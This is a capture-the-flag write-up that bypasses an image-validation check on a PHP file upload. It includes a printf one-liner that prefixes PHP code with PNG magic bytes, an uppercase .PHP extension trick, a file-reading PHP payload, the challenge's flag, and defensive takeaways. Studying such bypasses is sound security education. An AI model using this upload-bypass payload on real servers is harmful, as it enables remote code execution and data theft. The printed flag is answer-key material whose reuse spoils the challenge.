# OWASP Level 0x13 – Secure Storage Drive v3

**Category:** Web  
**Vulnerability:** Unrestricted File Upload – Image Validation Bypass  
**CWE:** CWE-434 – Unrestricted Upload of File with Dangerous Type  
**Difficulty:** Beginner

## 1. Overview

This challenge was another updated version of Secure Storage Drive.

Compared to Level 0x12, the developer introduced an additional validation using `exif_imagetype()` to ensure that uploaded files were images.

My objective was to bypass this new check and execute PHP code through the file upload functionality.

## 2. Inspecting the Source Code

The important part of the updated source code was:

```php
if (filesize($_FILES['file']['tmp_name']) > 1000) {
    $message = "File size too big";
} else if (!exif_imagetype($_FILES['file']['tmp_name'])) {
    $message = "File is not an image.";
} else {
    $path = generatePathFromFileName($_FILES['file']['name']);
    move_uploaded_file($_FILES['file']['tmp_name'], $path);
}
```

The new function was:

```php
exif_imagetype($_FILES['file']['tmp_name'])
```

Unlike the previous level, the application now checked the actual contents of the uploaded file to determine whether it was a valid image.

The extension blacklist from Level 0x12 was still present, so I also needed to bypass that check.

## 3. Bypassing Image Validation

I knew from the previous level that an uppercase `.PHP` extension could bypass the case-sensitive extension blacklist.

However, uploading ordinary PHP code was no longer sufficient because `exif_imagetype()` rejected it.

The solution was to add a valid PNG file signature (magic bytes) at the beginning of the file, followed by the PHP code.

The PNG signature is:

```text
89 50 4E 47 0D 0A 1A 0A
```

I created the test file using:

```bash
printf '%b' '\x89PNG\r\n\x1a\n<?php echo __DIR__; ?>' > inspect.PHP
```

After uploading it, the server accepted the file and executed the PHP code.

The output revealed the upload directory:

```text
/var/www/localhost/htdocs/images
```

This confirmed that the image validation had been bypassed successfully.

## 4. Finding the Flag

Using the same directory-enumeration technique as the previous level, I searched the current directory and its parent directories for a file containing `flag` in its name.

The search revealed:

```text
/var/www/localhost/htdocs/flag.php
```

I then created a PHP script to read its contents:

```php
<?php
echo file_get_contents('/var/www/localhost/htdocs/flag.php');
?>
```

I added the same PNG signature at the beginning and saved it as `read.PHP`.

After uploading the file, I inspected the page source because the page appeared blank.

The source revealed:

```php
<?php
    $flag="oswap{953c2a8bd23be83107db4ae836dfb325}";
?>
```

## 5. Flag

```text
oswap{953c2a8bd23be83107db4ae836dfb325}
```

## 6. Vulnerability Explanation

The application relied on `exif_imagetype()` to validate uploaded files.

However, this check only examined the file signature to identify its image type. It did not ensure that the rest of the file contained only valid image data.

By placing a valid PNG signature before PHP code, I was able to pass the image validation.

Combined with the uppercase `.PHP` extension bypass from Level 0x12, this allowed the server to execute the uploaded PHP code.

## 7. Key Takeaways

- Image signatures (magic bytes) are used to identify file formats.
- Checking only an image signature does not guarantee that a file is a safe image.
- File extensions and file contents must both be validated.
- Uploaded files should never be stored in an executable location.
- A secure upload system should use strict allowlisting, content validation, and safe storage locations.
